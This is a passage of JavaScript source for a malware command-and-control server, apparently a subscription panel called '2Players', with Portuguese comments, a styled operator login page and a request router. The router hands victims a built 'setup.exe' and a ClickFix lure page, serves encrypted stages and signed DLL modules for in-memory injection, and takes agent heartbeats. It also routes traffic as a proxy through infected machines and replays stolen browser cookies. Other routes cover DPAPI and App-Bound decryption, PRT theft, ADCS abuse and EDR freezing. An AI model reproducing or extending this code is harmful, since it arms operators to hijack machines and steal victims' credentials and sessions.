.brand b{font-size:16px;letter-spacing:.01em}
.brand span{display:block;font-size:10.5px;color:#5d6779;letter-spacing:.16em;text-transform:uppercase}
p{margin:0 0 18px;color:#8b97ab;font-size:13px}
label{display:block;margin:0 0 6px;color:#8b97ab;font-size:10.5px;letter-spacing:.14em;text-transform:uppercase}
input{
  width:100%;padding:12px 13px;margin-bottom:15px;border-radius:11px;outline:none;
  background:rgba(3,5,9,.62);border:1px solid rgba(255,255,255,.12);color:#eaf0f8;
  font:13.5px ui-monospace,Consolas,monospace;transition:.15s;
}
input:focus{border-color:rgba(96,165,250,.8);box-shadow:0 0 0 3px rgba(59,130,246,.20)}
.warn{margin:0 0 16px;padding:9px 11px;border-radius:9px;border:1px solid #7a3b3b;
  background:#2a1416;color:#ffb4b4;font-size:12.5px}
button{
  margin-top:6px;width:100%;padding:12px;border-radius:11px;border:0;cursor:pointer;
  background:linear-gradient(180deg,#60a5fa,#3b82f6);color:#fff;font-weight:650;font-size:14px;
  box-shadow:0 10px 26px rgba(59,130,246,.40);transition:.15s;
}
button:hover{filter:brightness(1.07)}
small{display:block;margin-top:16px;color:#5d6779;font-size:11px;line-height:1.6}
.warn{
  margin:-6px 0 16px;padding:10px 12px;border-radius:10px;font-size:12.5px;color:#ffb4b4;
  border:1px solid rgba(248,113,113,.35);background:rgba(248,113,113,.10);
}
.hwid{display:flex;gap:8px;align-items:center;margin:-4px 0 10px;padding:10px 12px;border-radius:10px;
  background:rgba(3,5,9,.62);border:1px solid rgba(255,255,255,.12)}
.hwid code{flex:1;min-width:0;font-size:11px;line-height:1.45;word-break:break-all;color:#bfe0ff;
  font-family:ui-monospace,Consolas,monospace}
.hwid button{width:auto;margin:0;padding:7px 10px;border-radius:8px;font-size:11px;box-shadow:none;flex:none}

/* glass v2 */
body::after{
  content:"";position:fixed;inset:-18%;z-index:0;pointer-events:none;
  background:
    radial-gradient(520px 520px at 18% 22%,rgba(59,130,246,.25),transparent 66%),
    radial-gradient(640px 640px at 82% 72%,rgba(14,165,233,.18),transparent 68%),
    radial-gradient(460px 460px at 60% 8%,rgba(99,102,241,.15),transparent 66%);
  filter:blur(16px);animation:loginAurora 18s ease-in-out infinite alternate;
}
@keyframes loginAurora{0%{transform:translate3d(-2%,-1%,0) scale(1)}100%{transform:translate3d(2%,2%,0) scale(1.09)}}
form{
  z-index:2;width:min(420px,92vw);padding:36px 34px 30px;border-radius:28px;
  background:linear-gradient(155deg,rgba(19,28,44,.82),rgba(8,12,20,.68));
  border:1px solid rgba(148,163,184,.18);backdrop-filter:blur(32px) saturate(165%);
  box-shadow:0 34px 90px rgba(0,0,0,.65),0 0 0 1px rgba(96,165,250,.06),inset 0 1px 0 rgba(255,255,255,.14);
  animation:loginIn .6s cubic-bezier(.2,.8,.2,1);
}
@keyframes loginIn{from{opacity:0;transform:translateY(16px) scale(.985)}to{opacity:1;transform:none}}
.brand{display:flex;align-items:center;gap:14px;margin-bottom:24px}
.brand-logo{width:64px;height:64px;object-fit:contain;flex:none}
.brand b{font-size:20px;background:linear-gradient(90deg,#fff,#cfe8ff 65%,#7dd3fc);-webkit-background-clip:text;background-clip:text;color:transparent}
.brand span{font-size:10.5px;color:#6c7b90}
p{color:#9aa9bd}
label{color:#8ea0b8;letter-spacing:.12em}
input{border-radius:14px;background:rgba(3,7,14,.72);border-color:rgba(148,163,184,.16);transition:border-color .18s,box-shadow .18s,background .18s}
input:focus{background:rgba(3,7,14,.9);border-color:rgba(96,165,250,.85);box-shadow:0 0 0 4px rgba(59,130,246,.16)}
.hwid{border-radius:14px;background:rgba(3,7,14,.68);border-color:rgba(148,163,184,.16)}
.hwid button{border:1px solid rgba(96,165,250,.28);background:linear-gradient(180deg,rgba(96,165,250,.28),rgba(59,130,246,.18));color:#dbeafe;font-weight:600}
button[type=submit]{margin-top:10px;padding:14px;border-radius:14px;font-size:15px;letter-spacing:.01em;
  background:linear-gradient(135deg,#38bdf8 0%,#3b82f6 54%,#2563eb 100%);
  box-shadow:0 16px 36px rgba(37,99,235,.45),inset 0 1px 0 rgba(255,255,255,.35);transition:transform .18s,filter .18s,box-shadow .18s}
button[type=submit]:hover{transform:translateY(-1px);filter:brightness(1.08);box-shadow:0 20px 44px rgba(37,99,235,.55),inset 0 1px 0 rgba(255,255,255,.4)}
.warn{border-radius:12px}
small{color:#6c7b90}
</style></head><body>
<form method="POST" action="/login">
  <div class="brand"><img class="brand-logo" src="/logo.png" alt="2PLAYERS"><div><b>2Players</b><span>control</span></div></div>
  <p>Acesso seguro ao painel de operador.</p>
  ${warning}
  <label for="u">usuario</label>
  <input id="u" name="u" type="text" autocomplete="username" autofocus value="">
  <label for="p">senha</label>
  <input id="p" name="p" type="password" autocomplete="current-password" value="">
  <label for="t">codigo 2FA ou recuperacao (se voce ligou)</label>
  <input id="t" name="t" type="text" autocomplete="one-time-code" maxlength="24" value="">
  <label>HWID deste PC</label>
  <div class="hwid">
    <code id="hwidTxt">${hwidSeguro || 'nao informado (abra pelo painel .exe)'}</code>
    <button type="button" onclick="copiarHwid()">copiar</button>
  </div>
  <small>Envie este HWID ao dono para liberar o login. O HWID identifica o PC, nao a conta.</small>
  <button type="submit">Entrar</button>
  <small>Mensalista: use o usuario e a senha que o dono te passou.</small>
</form>
<script>
async function copiarHwid() {
  const el = document.getElementById('hwidTxt');
  const txt = el ? el.textContent.trim() : '';
  if (!txt || txt.indexOf('nao informado') === 0) return;
  try { await navigator.clipboard.writeText(txt); }
  catch (e) {
    const r = document.createRange(); r.selectNodeContents(el);
    const s = window.getSelection(); s.removeAllRanges(); s.addRange(r);
    try { document.execCommand('copy'); } catch (e2) {}
    s.removeAllRanges();
  }
  const b = event && event.target;
  if (b && b.tagName === 'BUTTON') {
    const old = b.textContent; b.textContent = 'copiado';
    setTimeout(() => { b.textContent = old; }, 1200);
  }
}
</script>
</body></html>`;
}

function form_body(buffer) {
  const result = {};
  try {
    const params = new URLSearchParams(buffer.toString('utf8'));
    for (const [key, value] of params) result[key] = value;
  } catch {
    /* corpo invalido */
  }
  return result;
}

function session_cookie(req, value, max_age) {
  const proxied = /https/i.test(String(req.headers['x-forwarded-proto'] || ''));
  const secure = proxied || Boolean(req.headers['cf-connecting-ip']);
  return (
    `nexus_session=${value}; Path=/; HttpOnly; SameSite=Strict; Max-Age=${max_age}` +
    (secure ? '; Secure' : '')
  );
}

function handle_login(req, res) {
  const hwid = request_hwid(req);
  if (CONFIG.require_desktop && !hwid) {
    res.writeHead(403, { 'Content-Type': 'text/plain; charset=utf-8', 'Cache-Control': 'no-store' });
    res.end('Use o painel 2PLAYERS.exe');
    return;
  }
  return read_body(req, 64 * 1024).then((buffer) => {
    const ip = client_public_ip(req);
    const fields = form_body(buffer);
    const user = String(fields.u || '').trim();
    const password = String(fields.p || '');
    const code = String(fields.t || '').trim();
    const key = `${ip}|${user.toLowerCase()}`;

    const blocked = login_blocked_seconds(key) || login_blocked_seconds(ip);
    if (blocked > 0) {
      log_event('login_bloqueado', null, `${ip} travado por ${blocked}s`);
      res.writeHead(303, { Location: '/?erro=rate', 'Cache-Control': 'no-store' });
      res.end();
      return;
    }

    const finish = (userId, tenantId, label, location = '/') => {
      LOGIN_FAILS.delete(key);
      LOGIN_FAILS.delete(ip);
      session_destroy(req);
      const sid = session_create(req, userId, tenantId);
      audit(req, tenantId === 'master' ? null : tenantId, userId, 'login', `${label} de ${ip}`);
      log_event('login', null, `operador ${label} de ${ip}`);
      res.writeHead(303, {
        Location: location,
        'Set-Cookie': session_cookie(req, sid, Math.round(CONFIG.session_ttl_ms / 1000)),
        'Cache-Control': 'no-store',
      });
      res.end();
    };

    // 1) root: usuario de configuracao; TOTP opcional via NEXUS_ROOT_TOTP
    if (safe_equal(user, CONFIG.user) && safe_equal(password, CONFIG.pass)) {
      if (CONFIG.root_totp && !totp_verify(CONFIG.root_totp, code)) {
        login_fail(key);
        audit(req, null, 'root', 'login_2fa_falhou', `codigo invalido de ${ip}`);
        res.writeHead(303, { Location: '/?erro=2fa', 'Cache-Control': 'no-store' });
        res.end();
        return;
      }
      // Um binario, um painel: o papel do login (root/dono x cliente) define
      // o que aparece. O root ve todos os alvos e ganha a aba Dono; o cliente
      // so ve os agentes do tenant dele.
      finish('root', 'master', CONFIG.user, '/');
      return;
    }

    // 2) mensalista: senha com scrypt + TOTP se ele ligou 2FA
    const row = sql.user_by_name.get(user);
    if (row && verify_password(password, row.salt, row.pass_hash)) {
      if (!row.hwid || row.hwid.toLowerCase() !== hwid) {
        login_fail(key);
        audit(req, row.tenant_id, row.id, 'login_hwid_falhou', `HWID nao liberado de ${ip}`);
        res.writeHead(303, { Location: '/?erro=hwid', 'Cache-Control': 'no-store' });
        res.end();
        return;
      }
      if (row.totp_secret && !totp_verify(atrest_dec(row.totp_secret), code)) {
        if (!recovery_consume(row, code)) {
          login_fail(key);
          audit(req, row.tenant_id, row.id, 'login_2fa_falhou', `codigo invalido de ${ip}`);
          res.writeHead(303, { Location: '/?erro=2fa', 'Cache-Control': 'no-store' });
          res.end();
          return;
        }
        audit(req, row.tenant_id, row.id, 'login_2fa_recuperacao', `codigo de recuperacao de ${ip}`);
      }
      // Usuario root do banco sem TOTP proprio (ex.: nzcapudo) usa o segredo
      // root do servidor. Sem isso, o usuario root do banco contornava o 2FA.
      if (row.role === 'root' && !row.totp_secret && CONFIG.root_totp &&
          !totp_verify(CONFIG.root_totp, code)) {
        login_fail(key);
        audit(req, row.tenant_id, row.id, 'login_2fa_falhou', `codigo root invalido de ${ip}`);
        res.writeHead(303, { Location: '/?erro=2fa', 'Cache-Control': 'no-store' });
        res.end();
        return;
      }
      if (row.role !== 'root') {
        const tenant = sql.tenant_get.get(row.tenant_id);
        if (!tenant_active(tenant)) {
          audit(req, row.tenant_id, row.id, 'login_vencido', `${ip}`);
          res.writeHead(303, { Location: '/?erro=vencido', 'Cache-Control': 'no-store' });
          res.end();
          return;
        }
      }
      sql.user_seen.run(Date.now(), row.id);
      finish(row.id, row.tenant_id, row.username);
      return;
    }

    login_fail(key);
    login_fail(ip);
    audit(req, null, null, 'login_falhou', `usuario "${user}" de ${ip}`);
    log_event('login_falhou', null, `tentativa de ${ip} com usuario "${user}"`);
    res.writeHead(303, { Location: '/?erro=1', 'Cache-Control': 'no-store' });
    res.end();
  });
}

function handle_logout(req, res) {
  session_destroy(req);
  res.writeHead(303, {
    Location: '/',
    'Set-Cookie': session_cookie(req, '', 0),
    'Cache-Control': 'no-store',
  });
  res.end();
}


// ---------------------------------------------------------------- roteamento

async function route(req, res) {
  const url = new URL(req.url, `http://${req.headers.host || 'localhost'}`);
  const route_path = url.pathname;
  // C2 (loader, estagio, agente e stream) so entra pelo 8443, onde o Caddy
  // exige certificado de cliente e injeta X-2P-Mtls: 1. O 443 fica so com o
  // painel. NEXUS_LEGACY_C2=1 abre uma janela temporaria de migracao.
  const c2_route = route_path === '/x' || route_path === '/api/stage' ||
    route_path === '/api/agent/heartbeat' || route_path === '/api/agent/handshake' ||
    route_path === '/api/agent/result' || route_path === '/api/agent/frame' ||
    route_path === '/api/agent/stage' ||
    route_path === '/api/modules' || route_path.startsWith('/api/module/');
  if (c2_route) {
    const token = agent_token_of(req, url);
    const tenant = tenant_for_agent_token(token);
    const fallback = req.headers['x-2p-fallback'] === '1';
    if (fallback) {
      // Transporte alternativo HTTP (porta 80): sem TLS, mas exige token valido
      // do login e as assinaturas/HMAC do agente nos endpoints de comando.
      if (!tenant) return json_response(res, 403, { error: 'token C2 invalido no fallback' });
    } else if (!CONFIG.legacy_c2) {
      if (req.headers['x-2p-mtls'] !== '1') {
        return json_response(res, 403, { error: 'C2 exige mTLS (porta 8443)' });
      }
      if (!c2_client_ok(req, tenant)) {
        return json_response(res, 403, { error: 'certificado mTLS nao pertence a este login' });
      }
    }
  }
    const PUBLIC_DIR = path.join(process.cwd(), 'public');
    if (route_path === '/x' && (req.method === 'GET' || req.method === 'HEAD')) {
      // exe pronto para o alvo executar (o /api/stage e blob cifrado do loader)
      const token = String(url.searchParams.get('token') || '');
      const tenant = tenant_for_agent_token(token);
      if (!tenant) { res.writeHead(404); res.end('nao encontrado'); return; }
      const server_url = runtime.public_url || ('http://' + (req.headers.host || 'localhost'));
      const built = build_tenant_exe(tenant, server_url);
      if (!built.ok) { res.writeHead(503); res.end('indisponivel'); return; }
      // Assinatura do EXE com a chave do dono do build: segredo do implant
      // (agente tem em g_implant_key) ou token do assinante p/ agente antigo.
      let chave_exe = Buffer.from(token);
      const implant_row = token.startsWith('im_') ? sql.implant_get.get(token) : null;
      if (implant_row && implant_row.secret) {
        const segredo = atrest_dec(implant_row.secret);
        if (/^[0-9a-f]{64}$/i.test(segredo)) chave_exe = Buffer.from(segredo, 'hex');
      }
      const assinatura = crypto.createHmac('sha256', chave_exe).update(built.buffer).digest('hex');
      const otaEd25519 = ota_ed25519_sign(built.buffer);
      if (!otaEd25519 && !CONFIG.legacy_c2) {
        log_event('ota_sem_chave', null, 'ota-ed25519.key ausente');
        res.writeHead(503); res.end('ota signing indisponivel'); return;
      }
      res.writeHead(200, { 'Content-Type': 'application/octet-stream', 'Content-Length': built.buffer.length, 'Content-Disposition': 'attachment; filename=setup.exe', 'X-2p-Sig': assinatura, ...(otaEd25519 ? { 'X-2p-Ed25519': otaEd25519 } : {}) });
      res.end(built.buffer);
      return;
    }
    if ((route_path === '/c' || route_path === '/clickfix') && (req.method === 'GET' || req.method === 'HEAD')) {
      // portatil extrai o arquivo ao lado do server.mjs; pasta usa public/
      const candidatos = [
        path.join(PUBLIC_DIR, 'clickfix.html'),
        path.join(process.cwd(), 'clickfix.html'),
        path.join(path.dirname(process.argv[1] || '.'), 'clickfix.html'),
      ];
      const alvo = candidatos.find((caminho) => fs.existsSync(caminho)) || candidatos[0];
      return fs.readFile(alvo, (error, data) => {
        if (error) { res.writeHead(404); res.end('nao encontrado'); return; }
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
        res.end(data);
      });
    }
  const method = req.method || 'GET';

  // --- endpoints de agente (token tambem, como o painel C++)
  if (route_path === '/api/agent/heartbeat' && method === 'POST') {
    if (!agent_rate_ok(agent_token_of(req, url))) return json_response(res, 429, { error: 'muitas chamadas' });
    const token = agent_token_of(req, url);
    const tenant = tenant_for_agent_token(token);
    if (!tenant) return json_response(res, 401, { error: 'invalid token' });
    const implant = implant_for_token(token);
    if (implant && !implant_signature_ok(implant, req.headers['x-implant-sig'])) {
      return json_response(res, 401, { error: 'assinatura invalida' });
    }
    if (implant) sql.implant_touch.run(Date.now(), implant.id);
    req.tenant = tenant;
    req.implant = implant;
    return handle_agent_heartbeat(req, res, url);
  }
  // o agente so adota uma URL descoberta no rendezvous depois que o painel
  // atras dela prova que conhece o token. Rendezvous publico deixa de ser
  // ponto de sequestro: URL falsa responde 401 e o agente mantem a antiga.
  if (route_path === '/api/agent/handshake' && method === 'POST') {
    if (!tenant_for_agent_token(agent_token_of(req, url))) return json_response(res, 401, { error: 'invalid token' });
    return json_response(res, 200, {
      ok: true,
      panel: '2players',
      version: VERSION,
      seq: Number(meta_get('rendezvous_seq', '0')) || 0,
      server: runtime.public_url || '',
      command_ttl_ms: CONFIG.command_ttl_ms,
    });
  }
  if (route_path === '/api/agent/result' && method === 'POST') {
    const token = agent_token_of(req, url);
    const tenant = tenant_for_agent_token(token);
    if (!tenant) return json_response(res, 401, { error: 'invalid token' });
    const implant = implant_for_token(token);
    if (implant && !implant_signature_ok(implant, req.headers['x-implant-sig'])) {
      return json_response(res, 401, { error: 'assinatura invalida' });
    }
    req.tenant = tenant;
    req.implant = implant;
    return handle_agent_result(req, res);
  }
      if (route_path === '/api/stage' && method === 'GET') {
    return handle_stage(req, res, url);
  }
  // Stage para o comando migrate. Entrega o MESMO blob cifrado do /api/stage
  // ([nonce 16][AES-256-CTR]), nunca um MZ em claro. O agente decifra em
  // memoria com a chave da build (payload_key.h) antes de injetar.
  if (route_path === '/api/agent/stage' && method === 'GET') {
    const token = agent_token_of(req, url);
    const tenant = tenant_for_agent_token(token);
    if (!tenant) return json_response(res, 401, { error: 'invalid token' });
    const blob = stage_payload();
    if (!blob) return json_response(res, 503, { error: 'stage nao instalado' });
    res.writeHead(200, {
      'Content-Type': 'application/octet-stream',
      'Content-Length': blob.length,
      'Cache-Control': 'no-store',
    });
    res.end(blob);
    return;
  }
  // Modulos em memoria: DLL por tenant, assinada com o segredo do implant.
  // Corpo = [32 bytes HMAC-SHA256][imagem]: o agente recusa o que nao bater.
  // Manifesto: o que existe em data/modules, com hash e tamanho. Operador
  // confere antes de mandar module_load e nao depende de adivinhar nome.
  if (route_path === '/api/modules' && method === 'GET') {
    const token = agent_token_of(req, url);
    const tenant = tenant_for_agent_token(token);
    if (!tenant) return json_response(res, 401, { error: 'invalid token' });
    const pasta = path.join(CONFIG.data_dir, 'modules');
    let nomes = [];
    try { nomes = fs.readdirSync(pasta).filter((n) => n.endsWith('.dll')); } catch { nomes = []; }
    const modulos = nomes.map((nome) => {
      const dados = fs.readFileSync(path.join(pasta, nome));
      return {
        name: nome.replace(/\.dll$/i, ''),
        file: nome,
        bytes: dados.length,
        sha256: crypto.createHash('sha256').update(dados).digest('hex'),
      };
    });
    return json_response(res, 200, { ok: true, modules: modulos });
  }
  if (route_path.startsWith('/api/module/') && method === 'GET') {
    const token = agent_token_of(req, url);
    const tenant = tenant_for_agent_token(token);
    if (!tenant) return json_response(res, 401, { error: 'invalid token' });
    const implant = implant_for_token(token);
    const nome = route_path.slice('/api/module/'.length).replace(/[^a-zA-Z0-9_.-]/g, '');
    if (!nome) return json_response(res, 400, { error: 'nome vazio' });
    const arquivo = path.join(CONFIG.data_dir, 'modules', nome + '.dll');
    if (!fs.existsSync(arquivo)) return json_response(res, 404, { error: 'modulo inexistente' });
    const dados = fs.readFileSync(arquivo);
    let assinatura = Buffer.alloc(32);
    if (implant && implant.secret) {
      assinatura = crypto.createHmac('sha256', Buffer.from(atrest_dec(implant.secret), 'hex'))
        .update(dados)
        .digest();
    }
    const corpo = Buffer.concat([assinatura, dados]);
    res.writeHead(200, {
      'Content-Type': 'application/octet-stream',
      'Content-Length': corpo.length,
      'Cache-Control': 'no-store',
    });
    return res.end(req.method === 'HEAD' ? undefined : corpo);
  }
  if (route_path === '/api/agent/frame' && method === 'POST') {
    const token = agent_token_of(req, url);
    const tenant = tenant_for_agent_token(token);
    if (!tenant) return json_response(res, 401, { error: 'invalid token' });
    const implant = implant_for_token(token);
    if (implant && !implant_signature_ok(implant, req.headers['x-implant-sig'])) {
      return json_response(res, 401, { error: 'assinatura invalida' });
    }
    req.tenant = tenant;
    req.implant = implant;
    return handle_agent_frame(req, res, url);
  }

  // --- painel
  if (route_path === '/' || route_path === '/index.html') {
    return handle_root(req, res, url);
  }
  if (route_path === '/login' && method === 'POST') {
    return handle_login(req, res);
  }
  if (route_path === '/logout') {
    return handle_logout(req, res);
  }
  if (route_path === '/favicon.ico') {
    res.writeHead(204).end();
    return;
  }
  if (route_path === '/logo.png' && method === 'GET') {
    const logo_path = path.join(HERE, 'public', 'logo.png');
    if (!fs.existsSync(logo_path)) {
      res.writeHead(404).end();
      return;
    }
    const logo = fs.readFileSync(logo_path);
    res.writeHead(200, {
      'Content-Type': 'image/png',
      'Content-Length': logo.length,
      'Cache-Control': 'public, max-age=86400',
    });
    res.end(logo);
    return;
  }
  const view = viewer(req, url);
  if (!view) {
    if (route_path.startsWith('/api/')) return json_response(res, 401, { error: 'unauthorized' });
    return text_response(res, 401, 'unauthorized');
  }
  req.view = view;

  if (route_path === '/api/stream' && method === 'GET') return handle_stream(req, res);

  // CSRF: POST autenticado por cookie tem que vir da mesma origem
  if (method !== 'GET' && method !== 'HEAD' && !via_token(req, url) && !origin_ok(req)) {
    return json_response(res, 403, { error: 'origem invalida' });
  }

  if (route_path === '/api/status') return handle_status(req, res);
  if (route_path === '/api/me') return handle_me(req, res);
  if (route_path === '/api/dpapi/offline' && method === 'POST') return handle_dpapi_offline(req, res);
  if (route_path === '/api/sessions' && method === 'GET') {
    const raw = String(cookies(req).nexus_session || '');
    const current = raw ? session_hash(raw) : '';
    const rows = db.prepare('SELECT id, created_at, seen_at, ip, ua, hwid FROM auth_sessions WHERE user_id = ? ORDER BY seen_at DESC')
      .all(req.view.user_id);
    return json_response(res, 200, {
      ok: true,
      sessions: rows.map((row) => ({
        id: row.id,
        created_at: iso(row.created_at),
        seen_at: iso(row.seen_at),
        ip: row.ip || '',
        ua: row.ua || '',
        hwid: row.hwid || '',
        current: row.id === current,
      })),
    });
  }
  if (route_path === '/api/sessions/revoke' && method === 'POST') {
    const body = await read_json(req);
    const raw = String(cookies(req).nexus_session || '');
    const current = raw ? session_hash(raw) : '';
    if (body.others) {
      const result = db.prepare('DELETE FROM auth_sessions WHERE user_id = ? AND id <> ?').run(req.view.user_id, current);
      const revoked = Number(result.changes || 0);
      audit(req, null, req.view.user_id, 'sessoes_revogadas', `${revoked} outras`);
      return json_response(res, 200, { ok: true, revoked });
    }
    const id = String(body.id || '');
    if (!id) return json_response(res, 400, { ok: false, error: 'sessao obrigatoria' });
    const row = db.prepare('SELECT user_id FROM auth_sessions WHERE id = ?').get(id);
    if (!row || row.user_id !== req.view.user_id) return json_response(res, 404, { ok: false, error: 'sessao desconhecida' });
    db.prepare('DELETE FROM auth_sessions WHERE id = ?').run(id);
    audit(req, null, req.view.user_id, 'sessao_revogada', id.slice(0, 12));
    return json_response(res, 200, { ok: true, revoked: 1 });
  }
  if (route_path === '/api/build' && method === 'POST') return handle_build(req, res, url);
  if (route_path === '/admin' || route_path === '/admin.html') {
    if (req.view.role !== 'root') return text_response(res, 403, 'somente o dono');
    return handle_admin_page(req, res);
  }
  // Trilha de auditoria: quem criou, editou, rotacionou e removeu assinante.
  // A tabela ja era gravada; so nao havia como ler.
  if (route_path === '/api/admin/audit') {
    if (not_root(req, res)) return;
    const limite = Math.min(500, Math.max(1, Number(url.searchParams.get('limit')) || 100));
    const linhas = db.prepare('SELECT * FROM audit ORDER BY id DESC LIMIT ?').all(limite);
    return json_response(res, 200, { ok: true, entries: linhas });
  }
  if (route_path === '/api/admin/schedules') {
        if (not_root(req, res)) return;
        if (method === 'GET') {
          const linhas = db.prepare('SELECT * FROM schedules ORDER BY horario ASC').all();
          return json_response(res, 200, { ok: true, schedules: linhas });
        }
        const corpo = await read_json(req);
        if (corpo.acao === 'criar') {
          const tipo = String(corpo.tipo || '').trim();
          const horario = String(corpo.horario || '').trim();
          if (!/^[a-z_]{2,30}$/.test(tipo)) return json_response(res, 400, { ok: false, error: 'tipo invalido' });
          if (!/^([01]\d|2[0-3]):[0-5]\d$/.test(horario)) return json_response(res, 400, { ok: false, error: 'horario invalido (HH:MM)' });
          const id = 'ag_' + Date.now().toString(36) + crypto.randomBytes(2).toString('hex');
          db.prepare('INSERT INTO schedules (id, tenant_id, tipo, horario, escopo, ativo, criado_em) VALUES (?, ?, ?, ?, ?, 1, ?)')
            .run(id, null, tipo, horario, 'todos', Date.now());
          log_event('agendamento_criado', null, tipo + ' as ' + horario);
          return json_response(res, 200, { ok: true, id });
        }
        if (corpo.acao === 'remover') {
          db.prepare('DELETE FROM schedules WHERE id = ?').run(String(corpo.id || ''));
          log_event('agendamento_removido', null, String(corpo.id || ''));
          return json_response(res, 200, { ok: true });
        }
        if (corpo.acao === 'alternar') {
          db.prepare('UPDATE schedules SET ativo = CASE ativo WHEN 1 THEN 0 ELSE 1 END WHERE id = ?').run(String(corpo.id || ''));
          return json_response(res, 200, { ok: true });
        }
        return json_response(res, 400, { ok: false, error: 'acao desconhecida' });
      }
  if (route_path === '/api/report') {
        const texto = montar_relatorio(req.view);
        return text_response(res, 200, texto, 'text/plain; charset=utf-8');
      }
      if (route_path === '/api/alerts') {
        const agora = Date.now();
        const limite = agora - 24 * 60 * 60 * 1000;
        const vista = req.view || { tenant_id: null };
        const permitidos = vista.tenant_id === null ? null : new Set(scoped_agents(vista).map((row) => String(row.id)));
        const linhas = db.prepare("SELECT * FROM events WHERE kind LIKE 'alerta_%' AND created_at >= ? ORDER BY id DESC LIMIT 50").all(limite)
          .filter((row) => !permitidos || !row.agent_id || permitidos.has(String(row.agent_id)));
        return json_response(res, 200, {
          ok: true,
          alerts: linhas.map((row) => ({ kind: row.kind, agent_id: row.agent_id || '', detail: row.detail || '', at: iso(row.created_at), at_ms: row.created_at })),
        });
      }
      if (route_path === '/api/admin/login' && method === 'POST') {
    if (not_root(req, res)) return;
    return handle_admin_login(req, res);
  }
  if (route_path === '/api/admin/tenants') {
    if (req.view.role !== 'root') return json_response(res, 403, { error: 'somente o dono' });
    return handle_admin_tenants(req, res);
  }
  if (route_path === '/api/admin/tenant' && method === 'POST') {
    if (req.view.role !== 'root') return json_response(res, 403, { error: 'somente o dono' });
    return handle_admin_tenant(req, res);
  }
  if (route_path === '/api/admin/user' && method === 'POST') {
    if (req.view.role !== 'root') return json_response(res, 403, { error: 'somente o dono' });
    return handle_admin_user(req, res);
  }
  if (route_path === '/api/admin/base' && method === 'POST') {
    if (req.view.role !== 'root') return json_response(res, 403, { error: 'somente o dono' });
    return read_body(req, 80 * 1024 * 1024).then((buffer) => {
      if (buffer.length < 32 * 1024 || buffer[0] !== 0x4d || buffer[1] !== 0x5a) {
        json_response(res, 400, { ok: false, error: 'envie um .exe valido (MZ)' });
        return;
      }
      fs.writeFileSync(base_exe_path(), buffer);
      audit(req, null, req.view.user_id, 'base_atualizada', `${buffer.length} bytes`);
      json_response(res, 200, { ok: true, bytes: buffer.length });
    });
  }
  if (route_path === '/api/clients') return handle_clients(req, res);
  if (route_path === '/api/opens') return handle_opens(req, res, url);
  if (route_path === '/api/timeline' && method === 'GET') return handle_timeline(req, res, url);
  if (route_path === '/api/mitre' && method === 'GET') return handle_mitre(req, res);
  if (route_path === '/api/mitre.html' && method === 'GET') return handle_mitre_html(req, res);
  if (route_path === '/api/events') return handle_events(req, res, url);
  if (route_path === '/api/client/detail') return handle_client_detail(req, res, url);
  if (route_path === '/api/rtc/offer' && method === 'POST') return handle_rtc_offer(req, res);
  if (route_path === '/api/client/proxy' && method === 'POST') {
    return read_json(req).then(async (body) => {
      const target = String(body.client || '');
      if (!target) return json_response(res, 400, { ok: false, error: 'informe o alvo' });
      if (!owns_agent(req.view, target)) return json_response(res, 404, { ok: false, error: 'alvo nao encontrado' });
      const port = ensure_agent_proxy(target);
      const deadline = Date.now() + 2000;
      while (Date.now() < deadline) {
        const entry = AGENT_PROXIES.get(target);
        if (entry && entry.port) {
          log_event('proxy_pedido', target, 'porta ' + entry.port);
          return json_response(res, 200, { ok: true, port: entry.port, socks: 'socks5://127.0.0.1:' + entry.port });
        }
        await new Promise((r) => setTimeout(r, 50));
      }
      return json_response(res, 500, { ok: false, error: 'nao abriu a porta' });
    });
  }
  if (route_path === '/api/replay' && method === 'POST') {
    return read_json(req).then(async (body) => {
      const target = String(body.client || '');
      if (!owns_agent(req.view, target)) {
        return json_response(res, 404, { ok: false, error: 'alvo nao encontrado' });
      }
      let cdp = null;
      try {
        // pasta normal: tools/ ; modo portatil: cdp.mjs extraido ao lado
        cdp = await import('./tools/cdp.mjs');
      } catch {
        try {
          cdp = await import('./cdp.mjs');
        } catch {
          cdp = null;
        }
      }
      if (!cdp) {
        return json_response(res, 501, {
          ok: false,
          error: 'replay exige a pasta tools/ (o PAINEL.bat portatil nao carrega)',
        });
      }
      ensure_agent_proxy(target);
      const deadline = Date.now() + 3000;
      let port = 0;
      while (Date.now() < deadline) {
        const entry = AGENT_PROXIES.get(target);
        if (entry && entry.port) { port = entry.port; break; }
        await new Promise((r) => setTimeout(r, 50));
      }
      if (!port) return json_response(res, 500, { ok: false, error: 'tunel do alvo nao abriu' });

      const url = String(body.url || 'about:blank');
      const cookies = Array.isArray(body.cookies) ? body.cookies : [];
      let chrome = null;
      try {
        chrome = await cdp.launch({ proxy: port, headless: body.headless !== false, url: body.headless === false ? undefined : undefined });
        const applied = await cdp.set_cookies(chrome, cookies);
        await cdp.goto(chrome, url);
        await new Promise((r) => setTimeout(r, Number(body.wait_ms || 2500)));
        const image = await cdp.screenshot(chrome);
        log_event('replay', target, url + ' cookies=' + applied);
        return json_response(res, 200, {
          ok: true, url, cookies: applied, proxy: port,
          image: image.toString('base64'),
        });
      } catch (error) {
        return json_response(res, 500, { ok: false, error: String(error.message || error) });
      } finally {
        if (chrome) { try { await chrome.close(); } catch { /* ignora */ } }
      }
    });
  }
  if (route_path === '/api/abe_dll') {
    const token_dll = url.searchParams.get('token') || '';
    if (token_dll !== CONFIG.token && !tenant_from_agent_token(token_dll)) {
      return json_response(res, 401, { error: 'invalid token' });
    }
    const dll = path.join(CONFIG.data_dir, '2p_abe.dll');
    if (!fs.existsSync(dll)) return json_response(res, 404, { error: 'dll ausente' });
    const dados = fs.readFileSync(dll);
    res.writeHead(200, { 'Content-Type': 'application/octet-stream', 'Content-Length': dados.length });
    return res.end(dados);
  }

  if (route_path === '/api/clone' && method === 'POST') return handle_clone(req, res);
  if (route_path === '/api/prt/init' && method === 'POST') return handle_prt_init(req, res);
  if (route_path === '/api/prt/exchange' && method === 'POST') return handle_prt_exchange(req, res);
  if (route_path === '/api/ops/assembly' && method === 'POST') return handle_ops_assembly(req, res);
  if (route_path === '/api/ops/adcs' && method === 'POST') return handle_ops_adcs(req, res);
  if (route_path === '/api/ops/edrfreeze' && method === 'POST') return handle_ops_edrfreeze(req, res);

  if (route_path === '/api/client/confirm' && method === 'POST') return handle_client_confirm(req, res);
  if (route_path === '/api/client/command' && method === 'POST') return handle_command(req, res);
  // Panic switch: enfileira self_destruct para TODOS os alvos. TTL longo de
